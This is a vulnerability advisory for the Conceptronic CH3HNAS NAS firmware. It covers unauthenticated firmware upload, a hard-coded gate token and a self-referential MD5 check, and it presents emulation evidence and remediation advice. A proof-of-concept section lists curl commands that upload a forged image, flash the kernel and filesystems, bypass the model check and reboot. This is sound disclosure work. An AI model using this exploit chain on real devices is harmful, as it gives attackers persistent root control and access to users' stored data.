# Conceptronic CH3HNAS (C05-328) — Unauthenticated, unsigned firmware update (hard-coded token `Conceptronic2009`, self-referential MD5)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary: CWE-306 (Missing Authentication for Critical Function), CWE-798 (Use of Hard-coded Credentials), CWE-754 (fail-open check) |
| CVSS 3.1 | 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip` (`CH3HNAS_v2.4.11`, built 2011-09-22) |
| SHA-256 | `6147bc003278a136b2b12ae11508bde324554c1ca7a261e8e5e71d3294d701a0` |
| Vendor | Conceptronic |
| Firmware ID | B10-08 |
| Report date | 2026-12-29 |

## Summary

The web administration interface of the Conceptronic CH3HNAS (C05-328) NAS, firmware 2.4.11, has no server-side
authentication. "Being logged in" is a cookie that the firmware's own JavaScript looks at, and every CGI accepts the
constant string `Conceptronic2009` that the same JavaScript appends to each request. The upload CGI (`/cgi-bin/upload`)
performs no check at all. The upgrade script `/var/www/cgi-bin/setup.cgi` then unpacks the uploaded tar into `/tmp`,
compares each image only with the `.md5sum` file that travels in the same tar, and writes the image to flash with
`/bin/flashcp` as root. There is no signature, no key, no version check. Any client that can reach TCP port 80 of the
device can therefore replace the kernel, the initramfs and the application filesystem, and can also trigger the reboot
that activates them.

## Vulnerability Details

All paths below are inside the firmware: `bootfs.bin` (gzip → ext2 initramfs, mounted as `/`) and `filesystem.bin`
(SquashFS-LZMA, mounted as `/usr`); verbatim copies are in `emulation_evidence/static/`.

**1. No server-side login.** `httpd` (BusyBox v1.10.3) is started as `/sbin/httpd -h /var/www` without any
authentication option (`etc/sysconfig/libexec/modules/service/service_http_start`). The "login" is
`var/www/login.js:17-35`: the browser fetches `/cgi-bin/login.cgi?webmaster&...&Conceptronic2009`, the CGI prints the
stored `user:password` (`login.cgi:23-24`, factory default `admin:admin`), and the JavaScript compares it locally and
sets the cookie `2L:CH3HNAS`. The only use of that cookie is again JavaScript (`global.js:7`, `setup.cgi:4`).

**2. The only server-side check is a hard-coded string** (`setup.cgi:44-49`; identical in the 12 other CGIs):

![image](image/1.png)

The constant is published by the firmware itself:

![image](image/3.png)

`return` at this place terminates the script under the firmware's BusyBox ash 1.10.3 (checked with `qemu-arm`), so the
gate works as written — but it is a password that every client already has.

**3. `/cgi-bin/upload` has no check at all.** `tool_firmware.htm:57` posts the multipart form to `cgi-bin/upload`
(symlink to `/bin/upload`, CGIC 2.0, ARM). The binary stores the file as `/tmp/<client file name>` and answers
`document.location='/firmware_upgrade.htm?path=/tmp/%s'` (`emulation_evidence/static/upload_strings.txt`). No token,
no cookie, no MIME or size check.

**4. The updater: a circular MD5, then `flashcp`** (`setup.cgi:505-588`). `firmware_upgrade.htm:60` calls
`setup.cgi?Decompression&/tmp/<name>`; `Decompression` runs `tar xvf` into `/tmp/<name>/.tempByMapower`. Then
`innerdata.js:186-217` calls `Kernel_upgrade`, `Bootfs_upgrade` and `FileSystem_upgrade`:

![image](image/2.png)

`Bootfs_upgrade` (549-567) and `FileSystem_upgrade` (568-588) are identical apart from the file names and the targets
`/dev/mtd2` and `/dev/mtd3`. The expected digest is read from the package that is being verified, so the check only
detects a corrupted transfer; an attacker who modifies an image recomputes the `.md5sum` file. No RSA/ECDSA/certificate
or public key exists anywhere in the update path (strings of `setup.cgi`, `/bin/upload`, `/bin/flashcp`; the only
"verifying" there is the read-back check of the write). Whether the bootloader checks the kernel is unknown (see notes).

**5. The model check is attacker-controlled and fails open.** `Decompression` compares `/etc/model` of the device with
the `/etc/model` *inside the uploaded `bootfs.bin`* (lines 522-526) and stores the verdict in
`< extraction dir >/model`, i.e. inside the directory the attacker's tar was unpacked into. The upgrade step only
refuses when the verdict equals the string `fail` (line 538); anything else — including an unreadable verdict — is
flashed. A tar that contains a directory named `model` makes the verdict impossible to write and to read.

**6. No anti-rollback; unquoted `path`.** No version is compared anywhere (downgrade to any older or modified image).
`firmware=$(echo ${QUERY_STRING} | cut '-d&' -f2)` is used unquoted in `rm -rf`, `cd` and `tar` (lines 53-55, 507,
511-512); this looks like a command-injection surface but was not analysed further (see Verification notes).

## Proof of Concept

`poc/forge.py` builds the packages from the vendor tar; `poc/exploit.py` is the minimal end-to-end exploit
(`--stage upload` only uploads and unpacks, `flash` also calls the three `*_upgrade` steps, `reboot` also reboots).
All requests are plain HTTP without any cookie or credentials:

```sh
python3 poc/forge.py CH3HNAS-Funplug.2.4.11.bin pkgs            # forged.tar: modified uImage.bin + text filesystem.bin + recomputed .md5sum
curl -s -F 'file=@pkgs/forged.tar' http://DEVICE/cgi-bin/upload   # no token -> document.location='/firmware_upgrade.htm?path=/tmp/forged.tar'
curl -s 'http://DEVICE/cgi-bin/setup.cgi?Decompression&/tmp/forged.tar&1&Conceptronic2009'
curl -s 'http://DEVICE/cgi-bin/setup.cgi?Kernel_upgrade&/tmp/forged.tar&2&Conceptronic2009'      # -finish-  (/dev/mtd1)
curl -s 'http://DEVICE/cgi-bin/setup.cgi?Bootfs_upgrade&/tmp/forged.tar&3&Conceptronic2009'      # -finish-  (/dev/mtd2)
curl -s 'http://DEVICE/cgi-bin/setup.cgi?FileSystem_upgrade&/tmp/forged.tar&4&Conceptronic2009'  # -finish-  (/dev/mtd3)
curl -s 'http://DEVICE/cgi-bin/setup.cgi?reboot&/tmp/forged.tar&5&Conceptronic2009'               # setup.cgi:605-607 -> /bin/reboot
```

`-finish-` is the string the web UI shows as "OK" (`innerdata.js:193`). The scripts were only ever run against the
emulated device described next, never against real hardware.

## Emulation Verification

- **Level: full-system QEMU** (QEMU 10.2.1, `qemu-system-arm -M virt -cpu cortex-a15`, TCG). Guest: the firmware's own
  user space — BusyBox init, `rc.sysinit`, httpd, dropbear, samba from the unmodified `bootfs.bin` + `filesystem.bin` —
  on a substitute kernel (Debian `vmlinuz-6.1.0-50-armmp`), because the vendor uImage (Linux 2.6.24.4, OXNAS) produces
  no serial output on this machine (`emulation_evidence/original.*`). `emu_boot_probe.py` boots the system but reports
  `BootFail`/404 because the harness starts httpd with `/www`; the vendor script uses `-h /var/www` (`boot.json`).
- **Lab shims** (all listed in `emulation_evidence/poc-run/lab/poc-lab-modifications.txt`; `setup.cgi`, `upload`,
  `login.cgi`, `ajax.js` and httpd are unmodified): (a) `service_mount_system` gets 4 lines replaced so that the
  extracted SquashFS is bind-mounted as `/usr` (the VM has no MTD partitions); (b) `/bin/flashcp` is a stand-in that
  first runs the real vendor binary (kept as `flashcp.real`), prints its exit status and only then emulates a successful
  write, because the VM has no `/dev/mtdN`; (c) `/bin/mount` passes everything to BusyBox except `-o loop`, which the
  substitute kernel cannot do (`CONFIG_BLK_DEV_LOOP=m`, no `loop.ko`); for that call a small ext2 reader exports
  `etc/model` of the uploaded `bootfs.bin` so that the vendor comparison in lines 522-526 reads the real value.
- **Commands** (one VM at a time, port forwarded to `127.0.0.1` only, `restrict=on`):

```sh
bash poc/emu/build_lab.sh C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip _work/lab     # unpack + initramfs
bash poc/emu/run_poc.sh _work/lab _work/lab/_work/unpack/Firmware/CH3HNAS-Funplug.2.4.11.bin _work/run
```

- **Observed** (run 2026-12-29 11:40:01 - 11:43:02 CST, QEMU pid 493137, guest `192.168.0.35:80` forwarded to `127.0.0.1:46693`; raw
  data in `emulation_evidence/poc-run/`: `transcript.txt`, `results.json`, `http/*.raw`, `console.log`). httpd runs as
  `Uid: 0 0 0 0` (`tmpwatch.1.txt`). Every request was sent without a cookie or login:

| # | Request | Observed response |
|---|---|---|
| 1 | `setup.cgi?Kernel_upgrade&/tmp/forged.tar&<ms>` **without** token | gate: `document.cookie = "2L:"` + `location.replace ('/login.htm')` |
| 2 | same **with** `&Conceptronic2009` | passes the gate: `no` (nothing uploaded yet) |
| 3 | `login.cgi?webmaster&1&Conceptronic2009` | `admin:admin` |
| 4 | `POST /cgi-bin/upload` `forged.tar` (583,680 B) | `document.location='/firmware_upgrade.htm?path=/tmp/forged.tar'` in 63.1 s |
| 5 | `Decompression` | the 7 files are unpacked; uploaded bootfs reports model `CH3HNAS` |
| 6 | `Kernel_upgrade` | `/bin/flashcp uImage.bin /dev/mtd1`, md5 `114664fcbe312b4c29a380c17d35fc24` → `-finish-` |
| 7 | `Bootfs_upgrade` | `/bin/flashcp bootfs.bin /dev/mtd2` (vendor image) → `-finish-` |
| 8 | `FileSystem_upgrade` | `/bin/flashcp filesystem.bin /dev/mtd3`, md5 `07b10bd56322d86b8383db0d6be3bd36` (2 KB of text) → `-finish-` |
| 9 | `tampered.tar`: forged kernel, vendor `uImage.md5sum` kept | `error` (the MD5 comparison is the only gate) |
| 10 | `othermodel.tar`: bootfs whose model is `OTHERNAS` | `Decompression`: model `OTHERNAS`; `Kernel_upgrade`: `error` |
| 11 | `bypass.tar`: same plus a `model/` directory entry | `Decompression` lists `model/`; `Kernel_upgrade`: `-finish-` |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

The vendor `flashcp` binary really ran each time and printed `While trying to open /dev/mtd1 for read/write access:
No such file or directory` (exit status 1) — in the VM only, since no flash is emulated.

**Not verified:** a real flash write and the boot of the forged images (no flash exists in the VM, so the vendor
`flashcp` could not complete), the reboot step, the unquoted-`path` injection, and a vendor-sized package (the emulated
device accepts uploads at only ~10 KB/s, so the forged images are small: 16 KiB of the vendor uImage + a marker, 2 KiB
of text).

## Impact

An unauthenticated attacker on the LAN (or anywhere the device's port 80 is reachable, e.g. through a port forwarding)
installs arbitrary kernel, initramfs and system images and obtains persistent code execution as root on the next boot:
full confidentiality, integrity and availability loss of the device and of every share, backup and credential stored on
its disks. The same token also unlocks every other administration function (reading the admin password and the
configuration, resetting the device to the first-install wizard via `setup.cgi?reset`, rebooting).

## Suggested Remediation

1. Sign the images (e.g. RSA-3072/ECDSA P-256 over a manifest of `uImage.bin`, `bootfs.bin`, `filesystem.bin`) and
   verify the signature in `setup.cgi` before `flashcp` and in the bootloader before loading `mtd1`; reject unsigned
   images and images without a monotonic version.
2. Replace the static string with real server-side sessions (random, HttpOnly cookie issued after a login that is
   checked on the device), protect `upload` and all state-changing CGIs with it, and stop sending the password to the
   browser.
3. Fail closed: flash only when the verdict file exists and equals `success`, keep the verdict outside the extraction
   directory, quote all uses of `path`, and validate image headers before writing.

## Verification notes

- Re-verified against the real archive (read-only): RAR v4 → `Firmware/CH3HNAS-Funplug.2.4.11.bin` (tar) → `uImage.bin`
  md5 `1eebe81f91d979aeb7e902bea6850784`, `bootfs.bin` (gzip/ext2), `filesystem.bin` (SquashFS-LZMA, magic `shsq`,
  extracted with 7z). `setup.cgi` has 648 lines, sha256 `af2d8ca6…9847`. All line numbers of the original report
  (44-49, 53-55, 505-529, 530-548, 549-567, 568-588; `flashcp` at 539/558/577; `ajax.js:62`; `global.js:7`) are correct.
- Correction 1 (model check): the original report describes the fail-open case as "Decompression not run or mount
  failed". That is imprecise. Without `Decompression` the images are never unpacked (`no`), and when the loop mount
  fails the script still writes `fail` (lines 523-526) and refuses. The verdict is missing only when it cannot be
  stored or read, which the attacker controls because it lives in the extraction directory — shown dynamically with
  a `model/` directory entry (row 11).
- Correction 2 (`httpd.conf`): the original report speaks of "empty `/etc/httpd.conf`, no auth rules". `/etc/httpd.conf`
  is a symlink to the config partition and is only an enable flag read by `service_http_start`; httpd is started
  without `-c`/`-r`, so no auth file is consulted at all. The conclusion (no HTTP authentication) is unchanged.
- Addition: the login mechanism itself was not described. `login.cgi?webmaster` returns the stored `user:password`
  to any client that appends the token, and `login.js` compares it in the browser (row 3).
- Addition: the client-side cookie check of `setup.cgi:4` is printed into every CGI response and never stops the
  server-side processing; only the token gate does.
- Not done: `/bin/upload` was not disassembled (the original report's limitation 2 still applies); dynamically the
  client file name is used unchanged as `/tmp/<name>`. The `path` injection (original issue 5) stays at medium
  confidence. Whether the bootloader verifies the kernel before loading it from `mtd1` could not be checked (U-Boot is
  not part of the published archive).
- Lab artefacts: earlier attempts of this job are kept under `emulation_evidence/poc-run/discarded-runs/`. Runs 1-2
  were stopped by a bug in my own driver (the guest was not hanging), run 3 sent the gate requests only, run 4 used a
  vendor-sized upload that was too slow, run 5 was complete but made before the scripts were packaged, and run 6 was
  the first one with the packaged scripts: there `make_other_bootfs.sh` had a path bug, so the "other model" image had
  no `/etc/model` at all (`ext2cat: etc/model: not found`). The run listed above is the last one, made with the shipped
  `poc/` scripts only.

## References

- Firmware URL: http://download.conceptronic.net/firmware/C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip
- Firmware ID: B10-08 (original analysis: `state/batch_10_reports/B10-08/report.md`, verdict `NO_VERIFY`)
- Emulation evidence: `emulation_evidence/README_run.md` (boot record), `emulation_evidence/poc-run/` (this PoC run)
